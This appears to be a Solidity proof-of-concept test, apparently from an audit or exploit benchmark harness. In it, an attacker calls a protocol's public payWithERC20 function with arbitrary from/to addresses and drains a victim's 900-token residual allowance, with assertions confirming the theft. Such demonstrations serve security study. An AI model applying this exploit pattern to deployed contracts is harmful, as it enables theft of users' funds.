// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9104_L06_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 5000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        // normal protocol usage: top up 100, leaving 900 residual allowance
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupProtocol();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictim();

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 residual = mockToken.allowance(victim, address(blueprint));
        assertEq(residual, 900e18, "expected residual allowance");

        // Attacker abuses the public payWithERC20 with arbitrary from/to to spend
        // the victim's residual allowance to the protocol contract.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), residual, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 900e18, "attacker did not drain allowance");
        assertEq(victimBefore - mockToken.balanceOf(victim), 900e18, "victim did not lose funds");
    }
}
